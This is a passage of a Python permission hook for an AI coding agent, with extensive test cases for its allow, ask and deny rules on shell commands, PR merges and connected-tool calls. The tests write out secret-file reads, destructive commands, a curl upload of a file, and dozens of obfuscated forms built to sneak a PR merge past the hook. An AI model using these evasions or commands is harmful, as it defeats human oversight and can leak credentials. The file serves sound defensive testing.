            return f"{tool} {action or 'with no action'}"
        return "publishes to an existing artifact" if args.get('url') or args.get('slug') else None
    server, _, name = tool.rpartition('__')
    if name not in FREE_TOOLS.get(server, ()):
        return "a connected tool that sends, shares, deletes or is not on the free list"
    if server.endswith('Gmail'):
        labels = json.dumps([args.get('labelIds'), args.get('addLabelIds')]).upper()
        return "moves mail to trash or spam" if re.search(r'\b(?:TRASH|SPAM)\b', labels) else None
    if name == 'create_file':
        return "creates a file in a folder that may be shared" if args.get('parentId') else None
    if name == 'update_spreadsheet':
        kinds = [k.replace('_', '').lower() for r in _dicts(args['requests']) for k in r]
        return "deletes from or protects a sheet" if any(
            k.startswith('delete') or 'protectedrange' in k for k in kinds) else None
    if server.endswith('Claude_Docs') and name in ('create', 'update', 'batch'):
        ops = _dicts(args['batch']) if name == 'batch' else [args]
        if any(_about_comment(op) for op in ops):
            return "writes a comment in a doc"
        if name == 'batch' and any(op.get('verb') not in ('create', 'update') for op in ops):
            return "deletes in a doc"
        return "unknown kind of object in a doc" if name == 'create' and not args['object'] else None
    if name == 'publish_files':
        return "removes files from an artifact" if args.get('remove') or args.get('mode') == 'replace' else None
    if name in ('db_write', 'db_write_files'):
        ops = _dicts(args['ops' if name == 'db_write' else 'files'])
        deletes = any(op.get('op') not in ('set', 'merge', 'update') for op in ops)
        return "deletes from an artifact's database" if deletes else None
    return None


def connected(tool, args):
    why = _shares_or_deletes(tool, args)
    return ("ask", f"Policy check: {why}") if why else ("allow", "Policy: reads, drafts or edits only")


TESTS = [
    # loading .env files: allow
    ("set -a; . ./.env.example; [ -f .env ] && . ./.env; set +a; uv run pytest -q", "allow"),
    ("docker compose --env-file .env.p140 -f infra/compose.yaml up -d", "allow"),
    ("cd /x && source .env.aco50.test && uv run pytest", "allow"),
    ("make up ENV_FILE=.env.p1-08", "allow"),
    ("cp .env.example .env.aco233 && sed -i 's/^API_PORT=.*/API_PORT=8233/' .env.aco233", "allow"),
    ("sed -e 's/^A=.*/A=1/' .env.example > .env.aco233", "allow"),
    ("git add -A && git reset -q .env.p113 2>/dev/null", "allow"),
    ("rm -f .env.p1-08", "allow"),
    ("test -f .env && echo yes", "allow"),
    # reading .env files: ask
    ("cat .env", "ask"),
    ("grep POSTGRES_PASSWORD /home/filipe/aconta/.env", "ask"),
    ("head -5 .env.local", "ask"),
    ("grep -q '^COMPOSE_PROJECT_NAME' .env.aco74 && grep -c . .env.aco74", "allow"),
    ("grep -n 'URL' .env.aco74", "ask"),
    ("cp .env /tmp/x", "ask"),
    ("python3 x.py < .env", "ask"),
    ("docker compose --env-file .env config", "ask"),
    ("cat ~/.ssh/id_ed25519", "ask"),
    # SQL
    ("python3 - <<'EOF'\ns=open('t.py').read().replace('DROP TABLE a','DROP TABLE b')\nEOF", "allow"),
    ("grep -rn 'DROP TABLE' src", "allow"),
    ("docker exec odp-postgres psql -U odp -c 'DROP TABLE x'", "ask"),
    # dd / sudo / env
    ("python3 - <<'EOF'\nx = \"dd \"\nEOF", "allow"),
    ("dd if=/dev/zero of=/tmp/f bs=1M count=1", "ask"),
    ("ls -la ~ | grep -vE '\\.(bash|profile|sudo)'", "allow"),
    ("sudo apt-get install x", "ask"),
    ("timeout 60 sudo -S -p '' apt-get install x", "ask"),
    ("cd /x && sudo -n true", "ask"),
    ("docker exec c sh -c 'env | grep -E \"^ODP_\"'", "allow"),
    ("env", "ask"),
    ("printenv | head", "ask"),
    # unchanged rules
    ("git push --force origin feat/x", "ask"),
    ("git push origin main", "ask"),
    ("git push -u origin feat/x", "allow"),
    ("git reset --hard origin/main", "ask"),
    ("git clean -ndx | grep -v x", "allow"),
    ("git clean -fdx", "ask"),
    ("gh pr merge 3", "deny"),
    ("curl -X POST https://example.com -d @file", "deny"),
    ("docker compose -p aconta-p1 down -v", "ask"),
]


TESTS += [
    # with no hook context (no batch-mode checkout) every merge is denied, the coordinator's form included
    ("gh pr merge 3 --merge --match-head-commit 0123456789abcdef0123456789abcdef01234567", "deny"),
    ("gh pr merge 3 --merge", "deny"),
    ("gh pr merge --merge 12", "deny"),
    ("gh pr merge 12 --merge --admin", "deny"),
    ("gh pr merge 12 --merge --auto", "deny"),
    ("gh pr merge 12 --merge --delete-branch", "deny"),
    ("gh pr merge 12 --squash", "deny"),
    ("gh pr merge 12 --rebase", "deny"),
    ("gh pr merge 12 --merge -R o/r", "deny"),
    ("gh pr merge https://github.com/o/r/pull/12 --merge", "deny"),
    ("cd /home/u/proj && gh pr merge 12 --merge", "deny"),
    ("gh pr merge 12 --merge; echo done", "deny"),
    ("gh pr merge 12 --merge\ngh pr merge 13 --merge", "deny"),
    ("GH_REPO=o/r gh pr merge 3 --merge", "deny"),
    ("gh -R o/r pr merge 3", "deny"),
    ("gh api -X PUT repos/o/r/pulls/3/merge", "deny"),
    ("gh api graphql -f query='mutation{mergePullRequest(input:{pullRequestId:\"x\"}){clientMutationId}}'", "deny"),
    ("gh pr view 3 --json state", "allow"),
    ("gh pr create --title t --body-file pr.md", "allow"),
    ("git commit -q -m \"docs: the PR-merge rule\"", "allow"),
]
# merges hidden in data the other rules strip, or reshaped so bash still runs them (code-reviewer, round 1)
HIDDEN = [
    ("gh pr create --title t --body \"$(gh pr merge 3 --merge)\"", "deny"),
    ("gh pr comment 3 --body \"`gh pr merge 3`\"", "deny"),
    ("git commit -m \"`gh pr merge 3`\"", "deny"),
    ("cat <<EOF | bash\ngh pr merge 3 --merge\nEOF", "deny"),
    ("eval \"$(cat <<EOF\ngh pr merge 3 --merge\nEOF\n)\"", "deny"),
    ("gh pr \\\nmerge 3 --merge", "deny"),
    ("gh api -X PUT \\\n repos/o/r/pulls/3/merge", "deny"),
    ("gh api graphql -f query='mutation {\nmergePullRequest(input:{pullRequestId:\"x\"}){clientMutationId}}'", "deny"),
    ("gh pr \"merge\" 3", "deny"),
    ("gh pr 'merge' 3", "deny"),
    ("g\"\"h pr merge 3", "deny"),
    ("gh${IFS}pr${IFS}merge${IFS}3", "deny"),
    ("G=gh; $G pr merge 3", "deny"),
    ("curl -s -X PUT -H 'Authorization: x' https://api.github.com/repos/o/r/pulls/3/merge", "deny"),
    ("gh pr create --body \"then gh pr merge it\"", "deny"),     # text only: put it in --body-file
    # flags between pr and merge, and subcommands built at run time (code-reviewer, round 2)
    ("gh pr -R o/r merge 3 --merge", "deny"),
    ("gh pr --repo o/r merge 3", "deny"),
    ("gh pr --repo=o/r merge 3", "deny"),
    ("gh pr $'merge' 3", "deny"),
    ("gh pr $\"merge\" 3", "deny"),
    ("gh pr $'\\x6derge' 3", "deny"),
    ("gh pr {merge,x} 3", "deny"),
    ("M=merge; gh pr $M 3", "deny"),
    ("echo 3 | xargs gh pr merge", "deny"),
    ("bash -c 'gh pr merge 3'", "deny"),
    ("gh api -X PUT \"repos/o/r/pulls/$N/merge\"", "deny"),
]
TESTS += [
    # words near `pr` that are not a merge: allow
    ("gh pr create --title \"docs: merge two sections\" --body-file pr.md", "allow"),
    ("gh pr view 3 --json mergeable,mergeStateStatus,state", "allow"),
    ("git fetch origin && git merge origin/main && gh pr view 3", "allow"),
    ("gh pr list --json number --jq '.[] | \"\\(.number)\"'", "allow"),
    ("gh pr -R o/r view 3", "allow"),
    ("gh pr checks 3 --watch=false", "allow"),
]
TESTS += HIDDEN


# 2026-12-27: fewer false alarms. Each group has the recorded false alarm (allow), its real twin (ask) and
# the forms that must not slip through because quoted text is now skipped for some commands.
TESTS += [
    # words quoted as a search pattern, a plain awk program or a plain sed `s`: allow
    ("grep -n 'sudo x' notes.md", "allow"),
    ("grep -rnE \"docker volume rm|git reset --hard\" docs | head", "allow"),
    ("rg -n 'crontab -r' .", "allow"),
    ("cat a.json | jq -r '.x // \"sudo rm\"'", "allow"),
    ("ps aux | awk '/sudo / {print $2}'", "allow"),
    ("sed 's/^/sudo x /' a.txt", "allow"),
    ("sed -n -e 's|a|git reset --hard|p' a.txt", "allow"),
    ("cd /x && grep -c 'git push origin main' a 2>&1 | tail -3", "allow"),
    ("grep -n 'a' f; sudo reboot now", "ask"),
    ("grep 'a' f & 'sudo x' reboot", "ask"),
    ("grep -n 'a' f\nsudo reboot now", "ask"),
    ("grep -n 'a' f \\\n && sudo reboot now", "ask"),
    ("grep x\\' f ; sudo reboot ' '", "ask"),                 # an escaped quote opens no string
    ("grep x f # don't\nsudo reboot # it's", "ask"),          # nor does an apostrophe in a comment
    ("grep $'a\\'' f; sudo reboot 'x'", "ask"),               # $'…' has its own escapes
    ("grep \"$(echo \"a\" ; sudo reboot ; echo \"b\")\" f", "ask"),
    ("grep \"$(sudo cat /x)\" f", "ask"),
    ("grep \"`sudo cat /x`\" f", "ask"),
    ("grep 'a f; sudo reboot", "ask"),                        # unbalanced quote
    ("echo 'sudo reboot now' | bash", "ask"),
    ("awk 'BEGIN{print \"sudo reboot now\"}' | sh", "ask"),
    ("awk 'BEGIN{print \"sudo reboot now\"}' | env -i bash", "ask"),
    ("eval \"$(awk 'BEGIN{print \"sudo reboot now\"}')\"", "ask"),
    ("$(awk 'BEGIN{print \"sudo reboot now\"}')", "ask"),
    ("`awk 'BEGIN{print \"sudo reboot now\"}'`", "ask"),
    ("c=$(awk 'BEGIN{print \"sudo reboot now\"}'); $c", "ask"),
    ("X='sudo reboot now' grep a f; $X", "ask"),
    ("bash <(awk 'BEGIN{print \"sudo reboot now\"}')", "ask"),
    (". <(awk 'BEGIN{print \"sudo reboot now\"}')", "ask"),
    ("bash -c 'sudo reboot now'", "ask"),
    ("bash -c \"grep a f; sudo reboot now\"", "ask"),
    ("bash <<EOF\ngrep 'a' f\nsudo reboot now\nEOF", "ask"),
    ("cat <<EOF | bash\nsudo reboot now\nEOF", "ask"),
    ("awk 'BEGIN{system(\"sudo reboot now\")}'", "ask"),
    ("awk -v c='sudo reboot now' 'BEGIN{system(c)}'", "ask"),
    ("awk 'BEGIN{\"sudo cat /x\" | getline a}'", "ask"),
    ("awk 'BEGIN{print 1 | \"sudo tee /x\"}'", "ask"),
    ("awk -v c='sudo tee /x' 'BEGIN{print 1 | c}'", "ask"),
    ("awk -v f=system 'BEGIN{@f(\"sudo reboot now\")}'", "ask"),
    ("sed 's/.*/x; sudo reboot now/e' a", "ask"),
    ("sed '1e x; sudo reboot now' a", "ask"),
    ("sed -e 's/.*/x; sudo reboot now/' -e e a", "ask"),
    ("sed -e 's/.*/x; sudo reboot now/' -ee a", "ask"),
    ("sed -ne 's/.*/x; sudo reboot now/' --expression=e a", "ask"),
    ("sed -f x.sed -e 's/.*/x; sudo reboot now/' a", "ask"),
    ("sed \"s/.*/x; sudo reboot now/$F\" a", "ask"),
    ("sed 's/a\\\\/x; sudo reboot now/e;#/' f", "ask"),        # `\\\\` is a backslash: the next / ends the pattern
    ("awk 'BEGIN{print \"sudo reboot now\"}' | . /dev/stdin", "ask"),
    ("awk 'BEGIN{print \"sudo reboot now\"}' | at now", "ask"),
    ("awk 'BEGIN{print \"sudo reboot now\"}' | parallel", "ask"),
    ("awk 'BEGIN{print \"sudo reboot now\"}' | . /proc/self/fd/0", "ask"),
    ("awk 'BEGIN{print \"sudo reboot now\"}' | xargs -I{} env -S '{}'", "ask"),
    # a heredoc that a shell reads is code
    ("cat <<EOF | \\\nbash\nsudo reboot now\nEOF", "ask"),
    ("cat <<EOF |\nsudo reboot now\nEOF\nbash", "ask"),
    ("cat <<'EOF' | /bin/sh -s\nsudo reboot now\nEOF", "ask"),
    ("cat <<EOF | \"bash\"\nsudo reboot now\nEOF", "ask"),
    ("(cat <<EOF\nsudo reboot now\nEOF\n) | bash", "ask"),
    ("cat <<EOF |&\nsudo reboot now\nEOF\nbash", "ask"),
    ("cat <<EOF | # c\nsudo reboot now\nEOF\nbash", "ask"),
    ("cat <<EOF | ash\nsudo reboot now\nEOF", "ask"),
    ("cat <<EOF > f && sudo reboot now\nx\nEOF", "ask"),       # the opening line goes on after the marker
    ("cat <<EOF > f; docker push y\nx\nEOF", "deny"),
    ("cat > docs/eval.md <<'EOF'\nthen docker push x\nand sudo reboot now\nEOF", "allow"),
    ("eval \"$(cat <<EOF\nsudo reboot now\nEOF\n)\"", "ask"),
    ("bash \\\n<<EOF\nsudo reboot now\nEOF", "ask"),
    ("cat <<EOF |\u00a0bash\nsudo reboot now\nEOF", "ask"),
    ("cat <<EOF > notes.sh.md\nsudo reboot now\nEOF", "allow"),
    ("cat <<EOF | grep x\nsudo reboot now\nEOF", "allow"),
    # a variable set in front of a command does not hide it
    ("X=1 sudo ls", "ask"),
    ("X=\"a b\" Y='c d' sudo ls", "ask"),
    ("A=1 B='2' sudo ls", "ask"),
    ("X=$(date) sudo ls", "ask"),
    ("X=1 \\\n sudo ls", "ask"),
    ("ls\nX=1 sudo ls", "ask"),
    ("X=\u0661 sudo ls", "ask"),
    ("X=1 bash -c 'sudo ls'", "ask"),
    ("X=1 bash <<EOF\nsudo ls\nEOF", "ask"),
    ("COMPOSE_PROJECT_NAME=x docker compose down -v", "ask"),
    ("X=1 rm -rf ~", "deny"),
    ("X=1 docker push y", "deny"),
    ("X=1 ls", "allow"),
    ("rg --pre 'sudo x' a f", "ask"),
    ("find . -exec 'sudo x' rm {} +", "ask"),
    ("xargs 'sudo x' rm < list", "ask"),
    ("grep -h x '/home/u/.ssh/config'", "ask"),               # a quoted secret path is still read
    ("grep x \"$HOME/.aws/credentials\"", "ask"),
    ("grep x '.env'", "ask"),
    ("grep 'x' f | psql -c 'DROP TABLE x'", "ask"),
    # DENY and merge rules read the raw text
    ("grep 'gh pr merge 3' f", "deny"),
    ("grep -n 'a' f; rm -rf ~", "deny"),
    # crontab: listing is free
    ("crontab -l", "allow"),
    ("crontab -l 2>/dev/null | grep -v x", "allow"),
    ("crontab -l; ls", "allow"),
    ("crontab -l > /tmp/cron.bak 2>&1", "allow"),
    ("crontab -l >/dev/null -r", "ask"),
    ("crontab -l 2>&1 -r", "ask"),
    ("crontab -l &>/dev/null -r", "ask"),
    ("crontab -l &>/dev/null", "allow"),
    ("crontab -l & ls", "allow"),
    ("crontab", "ask"),
    ("crontab -", "ask"),
    ("crontab -e", "ask"),
    ("crontab -r", "ask"),
    ("crontab /tmp/x", "ask"),
    ("crontab -l -r", "ask"),
    ("crontab -l \\\n -r", "ask"),
    ("crontab -l\u00a0-r", "ask"),
    ("crontab '-r'", "ask"),
    ("crontab -l | grep -v x | crontab -", "ask"),
    ("crontab -l\ncrontab -r", "ask"),
    ("cat <<EOF | sh\ncrontab -r\nEOF", "ask"),
    ("echo $(crontab -r)", "ask"),
    # environment: names only are free
    ("env | cut -d= -f1", "allow"),
    ("env | cut -d= -f1 | sort", "allow"),
    ("docker exec c sh -c 'env | cut -d= -f1'", "allow"),
    ("env | cut -d= -f1,2", "ask"),
    ("env | cut -d= -f2", "ask"),
    ("env | cut -d= -f1 >/dev/null --complement", "ask"),
    ("env | cut -d= -f1 &>/dev/null --complement", "ask"),
    ("env | cut -d= -f1-", "ask"),
    ("env | cut -d= -f1 --complement", "ask"),
    ("env | cut -d= -f\u0661", "ask"),
    ("env | cut -d= -f1 \\\n --complement", "ask"),
    ("env | cut -d= -f\"1,2\"", "ask"),
    ("env | cut -d= -f1; env", "ask"),
    ("env | cut -d= -f1\nprintenv", "ask"),
    ("env | cut -c1-80", "ask"),
    ("env | sort", "ask"),
    # with no proof of whose stack it is
    ("docker volume rm x_db", "ask"),
    ("docker compose down -v", "ask"),
]


# the hook entry point: (raw hook input, want). A full input whose cwd is no batch-mode checkout denies;
# malformed input that names a merge is denied, not passed through; other tools pass through.
HANDLE_TESTS = [
    ('{"tool_name": "Bash", "cwd": "/home/u/proj", "tool_input": {"command": "gh pr merge 12 --merge"}}', "deny"),
    ('{"tool_name": "Bash", "tool_input": {"command": "gh pr merge 3 --merge"', "deny"),
    ('{"tool_name": "Bash", "tool_input": {"command": "gh pr view 3"}}', "allow"),
    ('{"tool_name": "Read", "tool_input": {}}', None),
    ('{"tool_name": "Bash", "tool_input": {"command": "ls"', "ask"),      # input that cannot be read asks
    ('[]', "ask"),
]


def _git(cwd, *args):
    import subprocess
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@t", "-c", "commit.gpgsign=false",
                    "-c", "init.defaultBranch=main", *args], cwd=cwd, check=True, capture_output=True, env=_git_env())


def _repo(root, name, agents, branch="main", uncommitted=None, unpushed=None):
    """A main checkout whose AGENTS.md is pushed to a local bare origin; optionally a later local edit
    left uncommitted, or committed and not pushed."""
    import os
    path = os.path.join(root, name)
    os.makedirs(path)
    _git(path, "init", "-q", "-b", branch)
    with open(os.path.join(path, "AGENTS.md"), "w") as f:
        f.write(agents)
    _git(path, "add", "AGENTS.md")
    _git(path, "commit", "-q", "-m", "init")
    _git(root, "clone", "-q", "--bare", path, path + ".git")
    _git(path, "remote", "add", "origin", path + ".git")
    _git(path, "fetch", "-q", "origin")
    for text, commit in ((uncommitted, False), (unpushed, True)):
        if text is not None:
            with open(os.path.join(path, "AGENTS.md"), "w") as f:
                f.write(text)
            if commit:
                _git(path, "commit", "-q", "-am", "local")
    return path


BATCH = "- **Batch mode (Filipe, test):** the coordinator merges green Lo and Med PRs.\n"
RUSH = "- **Rush mode (Filipe, test):** the coordinator merges.\n"
ACONTA_LIKE = ("# P\n\n## 4. Required workflow\n\nSteps.\n\n### Agent workflow\n\n- **Profile:** reviewed\n" + BATCH +
               "\n## 5. Hard rules\n\n- none\n")
NO_LINE = "# P\n\n## 4. Required workflow\n\n### Agent workflow\n\n- **Profile:** reviewed\n\n## 5. Hard rules\n"
OUTSIDE = "# P\n\n### Agent workflow\n\n- **Profile:** reviewed\n\n## 5. Hard rules\n\n" + BATCH
H2 = "# P\n\n## Agent workflow\n\n- **Profile:** reviewed\n" + BATCH + "\n## Other\n"
FENCED = "# P\n\n## Template\n\n```markdown\n## Agent workflow\n\n" + BATCH + "```\n"
COMMENTED = "# P\n\n## Agent workflow\n\n- **Profile:** reviewed\n<!--\n" + BATCH + "-->\n"
RUSH_ONLY = "# P\n\n## Agent workflow\n\n- **Profile:** reviewed\n" + RUSH + "\n## Other\n"


COMMIT = "0123456789abcdef0123456789abcdef01234567"
FULL = f"--merge --match-head-commit {COMMIT}"
MERGE = f"gh pr merge 12 {FULL}"
YES = f"allowed o/r 12 {COMMIT}"
# the allowed form, reshaped, hidden or changed: refused before the merge check is asked
RESHAPED = [
    # a newline, quote, substitution, variable or line continuation inside it
    f"gh pr merge 12 --merge\n--match-head-commit {COMMIT}", f"gh pr merge 12 --merge --match-head-commit\n{COMMIT}",
    f"gh pr merge\n12 {FULL}", f"\n{MERGE}", f"gh pr merge 12 \\\n{FULL}", f"gh pr \\\nmerge 12 {FULL}",
    f'gh pr "merge" 12 {FULL}', f"gh pr 'merge' 12 {FULL}", f'g""h pr merge 12 {FULL}', f"gh pr $'merge' 12 {FULL}",
    f'gh pr merge "12" {FULL}', f'gh pr merge 12 --merge --match-head-commit "{COMMIT}"',
    f"gh pr merge 12 --merge --match-head-commit {COMMIT[:20]}''{COMMIT[20:]}",
    "gh pr merge 12 --merge --match-head-commit $C", "gh pr merge 12 --merge --match-head-commit $(git rev-parse HEAD)",
    "gh pr merge 12 --merge --match-head-commit `git rev-parse HEAD`", f"gh pr merge $N {FULL}",
    f"gh${{IFS}}pr${{IFS}}merge${{IFS}}12 {FULL}", f"G=gh; $G pr merge 12 {FULL}", f"M=merge; gh pr $M 12 {FULL}",
    f"gh pr {{merge,x}} 12 {FULL}",
    # run by something else, or next to something else
    f"cat <<EOF | bash\n{MERGE}\nEOF", f"bash <<'EOF'\n{MERGE}\nEOF", f'eval "{MERGE}"', f"bash -c '{MERGE}'",
    f'echo "$({MERGE})"', f'gh pr comment 3 --body "`{MERGE}`"', f'gh pr create --body "then {MERGE}"',
    f"echo 12 | xargs gh pr merge {FULL}", f"({MERGE})", f"{MERGE}; echo done", f"{MERGE} && echo done",
    f"{MERGE} | cat", f"{MERGE} &", f"{MERGE} > f", f"{MERGE} # note", f"{MERGE}\n{MERGE}", f"true && {MERGE}",
    f"env {MERGE}", f"GH_REPO=o/r {MERGE}", f"/usr/bin/{MERGE}", f"command {MERGE}",
    # characters that only look like a space, a digit or a dash
    MERGE.replace("12 ", "12\u00a0"), MERGE.replace("commit ", "commit\u00a0"), MERGE.replace("commit ", "commit\u2003"),
    MERGE.replace("12 ", "12\v"), f"{MERGE}\r", f"{MERGE}\u00a0", MERGE.replace("merge 12", "merge \u0661\u0662"),
    MERGE.replace(COMMIT, "\u0660" + COMMIT[1:]), MERGE.replace(COMMIT, "\uff10" + COMMIT[1:]),
    MERGE.replace("--merge", "\u2014merge"),
    # another way to name the commit
    f"gh pr merge 12 --merge --match-head-commit {COMMIT[:39]}", f"gh pr merge 12 --merge --match-head-commit {COMMIT[:7]}",
    f"{MERGE}0", MERGE.replace(COMMIT, COMMIT.upper()), MERGE.replace(COMMIT, "g" + COMMIT[1:]),
    MERGE.replace(COMMIT, "HEAD"), "gh pr merge 12 --merge --match-head-commit",
    # another flag, order or target
    f"gh pr merge 12 --match-head-commit {COMMIT}", f"gh pr merge 12 --squash --match-head-commit {COMMIT}",
    f"gh pr merge 12 --rebase --match-head-commit {COMMIT}", f"{MERGE} --admin", f"{MERGE} --auto",
    f"{MERGE} --delete-branch", f"{MERGE} -d", f"{MERGE} --merge", f"{MERGE} --match-head-commit {COMMIT}",
    f"gh pr merge 12 --merge {FULL}", f"{MERGE} -R o/r", f"gh pr merge 12 --merge --match-head-commit={COMMIT}",
    f"gh pr merge --merge 12 --match-head-commit {COMMIT}", f"gh pr merge {FULL} 12", f"gh pr merge {FULL}",
    f"gh pr merge 12 --match-head-commit {COMMIT} --merge", f"gh -R o/r pr merge 12 {FULL}",
    f"gh pr -R o/r merge 12 {FULL}", f"gh pr merge https://github.com/o/r/pull/12 {FULL}",
    f"gh pr merge abc {FULL}", f"gh pr merge 12a {FULL}", f"gh pr merge 012 {FULL}", f"gh pr merge 0 {FULL}",
    f"gh pr merge -12 {FULL}", f"gh pr merge 12 13 {FULL}",
]
# what the merge check may do: (the fake's code, want, words the answer must show)
ANSWERS = [
    (f"print({YES!r})", "allow", ""),
    ("print('refused: above the level')", "deny", "no clear"),                       # exit 0 without the yes
    ("print('refused: above the level'); sys.exit(1)", "deny", "refused: above the level"),
    ("print('cannot tell: no reply'); sys.exit(2)", "deny", "cannot tell: no reply"),
    ("print('would be allowed, but no yes was saved'); sys.exit(3)", "deny", "no clear"),
    *((f"print({YES!r}); sys.exit({code})", "deny", "no clear") for code in (1, 2, 3, 4)),   # the right text, another code
    ("", "deny", "no clear"),                                                        # exit 0 and no output
    ("sys.exit(1)", "deny", "no clear"),
    (f"print({YES!r}, file=sys.stderr)", "deny", "no clear"),
    ("raise RuntimeError('broken')", "deny", "no clear"),
    (f"print({YES!r}, flush=True); os.kill(os.getpid(), 9)", "deny", "no clear"),
    ("print('refused: a'); print('refused: b'); sys.exit(1)", "deny", "no clear"),
    *((f"print({text!r})", "deny", "no clear") for text in (
        f"{YES}\n{YES}", f"{YES}\n", f"\n{YES}", f"x\n{YES}", f"{YES} ", f" {YES}", f"{YES} x", f"{YES}\r", YES.upper(),
        "allowed", f"allowed 12 {COMMIT}", f"allowed o/r/x 12 {COMMIT}", f"allowed  o/r 12 {COMMIT}", f"not {YES}",
        f"allowed o/r 13 {COMMIT}", f"allowed o/r 012 {COMMIT}", f"allowed o/r 12 {COMMIT[::-1]}",
        f"allowed o/r 12 {COMMIT[:7]}", f"allowed o/r \u0661\u0662 {COMMIT}")),
    (f"sys.stdout.write({YES!r})", "deny", "no clear"),                              # cut off before the line ends
    (f"sys.stdout.buffer.write(b'\\xff' + {YES!r}.encode() + b'\\n')", "deny", "no clear"),
    ("sys.stdout.buffer.write(b'refused: \\xff\\n'); sys.exit(1)", "deny", "refused: "),
    (f"print({YES!r}, flush=True); time.sleep(60)", "deny", "in time"),              # a yes, but it does not end
]


def batch_tests():
    """Merge rule against throwaway repos and a fake merge check, never the installed one: (command, hook input, want)."""
    import os, tempfile, time
    global MERGE_CHECK, MERGE_SECONDS
    bad = n = 0
    saved = MERGE_CHECK, MERGE_SECONDS, os.environ.get("CLAUDE_PROJECT_DIR")
    with tempfile.TemporaryDirectory() as root:
        MERGE_CHECK, log = os.path.join(root, "fake.py"), os.path.join(root, "asked")

        def answer(code):
            with open(MERGE_CHECK, "w") as f:
                f.write(f"import json, os, sys, time\nwith open({log!r}, 'a') as f:\n"
                        f"    f.write(json.dumps(sys.argv[1:]) + '\\n')\n{code}\n")

        def asked():
            """What reached the merge check since the last look."""
            if not os.path.exists(log):
                return []
            with open(log) as f:
                calls = [json.loads(line) for line in f]
            os.remove(log)
            return calls

        def started_in(folder):
            os.environ.pop("CLAUDE_PROJECT_DIR", None)
            if isinstance(folder, str):
                os.environ["CLAUDE_PROJECT_DIR"] = folder

        once = [["may-merge", "--hook", "12", COMMIT]]
        answer(f"print({YES!r})")
        main = _repo(root, "proj", ACONTA_LIKE)
        wt = os.path.join(root, "proj-wt")
        _git(main, "worktree", "add", "-q", "-b", "feat/x", wt)
        other = _repo(root, "other", NO_LINE)
        unc = _repo(root, "unc", NO_LINE, uncommitted=ACONTA_LIKE)
        unpushed = _repo(root, "unpushed", NO_LINE, unpushed=ACONTA_LIKE)
        fenced = _repo(root, "fenced", FENCED)
        commented = _repo(root, "commented", COMMENTED)
        outside = _repo(root, "outside", OUTSIDE)
        h2 = _repo(root, "h2", H2)
        rush = _repo(root, "rush", RUSH_ONLY)
        dev = _repo(root, "dev", ACONTA_LIKE, branch="dev")
        master = _repo(root, "master", ACONTA_LIKE, branch="master")
        plain = os.path.join(root, "plain")
        os.makedirs(plain)
        ok = MERGE
        cases = [
            (ok, {"cwd": main}, "allow"),
            (f"  {MERGE}\n", {"cwd": main}, "allow"),
            ("gh pr merge 12 --merge", {"cwd": main}, "deny"),          # the old form, without a commit
            ("gh pr merge --merge 12", {"cwd": main}, "deny"),
            ("  gh pr merge 12 --merge\n", {"cwd": main}, "deny"),
            (ok, {"cwd": h2}, "allow"),
            (ok, {"cwd": master}, "allow"),
            (ok, {"cwd": wt}, "deny"),                        # an issue thread's worktree
            (ok, {"cwd": other}, "deny"),                     # another project, no Batch mode line
            (ok, {"cwd": unc}, "deny"),                       # line only in the working tree
            (ok, {"cwd": unpushed}, "deny"),                  # line in a local commit not on origin
            (ok, {"cwd": fenced}, "deny"),                    # line inside a code fence
            (ok, {"cwd": commented}, "deny"),                 # line inside an HTML comment
            (ok, {"cwd": outside}, "deny"),                   # line outside "Agent workflow"
            (ok, {"cwd": rush}, "deny"),                      # the old Rush mode line no longer counts
            (ok, {"cwd": dev}, "deny"),                       # main checkout not on main
            (ok, {"cwd": main, "agent_id": "a1", "agent_type": "general-purpose"}, "deny"),
            (ok, {"cwd": main, "agent_type": "code-reviewer"}, "deny"),
            (ok, {"cwd": main, "agent_id": "a1"}, "deny"),
            (ok, {"cwd": plain}, "deny"),
            (ok, {"cwd": os.path.join(root, "missing")}, "deny"),
            (ok, {"cwd": 12}, "deny"),
            (ok, {}, "deny"),
            (ok, None, "deny"),
            (ok, "not a dict", "deny"),
            ("gh pr merge --merge\n12", {"cwd": main}, "deny"),         # bash runs a bare merge, then `12`
            ("gh pr merge 12\n--merge", {"cwd": main}, "deny"),
            ("\ngh pr merge 12 --merge", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge", {"cwd": main}, "deny"),     # non-ASCII space
            ("gh pr merge ١٢ --merge", {"cwd": main}, "deny"),  # non-ASCII digits
            ("gh pr merge abc --merge", {"cwd": main}, "deny"),
            ("gh pr merge 12a --merge", {"cwd": main}, "deny"),
            ("gh pr merge --merge", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge --admin", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge --auto", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge --delete-branch", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge --merge", {"cwd": main}, "deny"),
            ("gh pr merge 12 --squash", {"cwd": main}, "deny"),
            ("gh pr merge 12 --rebase", {"cwd": main}, "deny"),
            ("gh pr merge 12", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge -R o/r", {"cwd": main}, "deny"),
            ("gh -R o/r pr merge 12 --merge", {"cwd": main}, "deny"),
            ("gh pr merge https://github.com/o/r/pull/12 --merge", {"cwd": main}, "deny"),
            (f"cd {main} && gh pr merge 12 --merge", {"cwd": wt}, "deny"),
            (f"cd {main} && {MERGE}", {"cwd": wt}, "deny"),
            ("GH_REPO=o/r gh pr merge 12 --merge", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge; echo done", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge && echo done", {"cwd": main}, "deny"),
            ("gh pr merge 12 --merge\ngh pr merge 13 --merge", {"cwd": main}, "deny"),
            ("gh api -X PUT repos/o/r/pulls/12/merge", {"cwd": main}, "deny"),
        ]
        # every hidden or reshaped merge is denied, even from the batch-mode checkout (lesson L206)
        cases += [(cmd, {"cwd": main}, "deny") for cmd, want in HIDDEN if want == "deny"]
        cases += [(cmd, {"cwd": main}, "deny") for cmd in RESHAPED]
        # the thread started in the folder it is in now, unless the case names another one
        clone, sub, link = os.path.join(root, "clone"), os.path.join(main, "sub"), os.path.join(root, "link")
        _git(root, "clone", "-q", main + ".git", clone)
        os.makedirs(sub)
        os.symlink(main, link)
        moved, on_main = _repo(root, "moved", ACONTA_LIKE), os.path.join(root, "on-main")
        _git(moved, "checkout", "-q", "-b", "feat/y")
        _git(moved, "worktree", "add", "-q", on_main, "main")
        cases.append((ok, {"cwd": on_main}, "deny"))           # a worktree, even on main
        here = os.getcwd()
        os.chdir(main)                                         # so an empty or relative start folder would fit
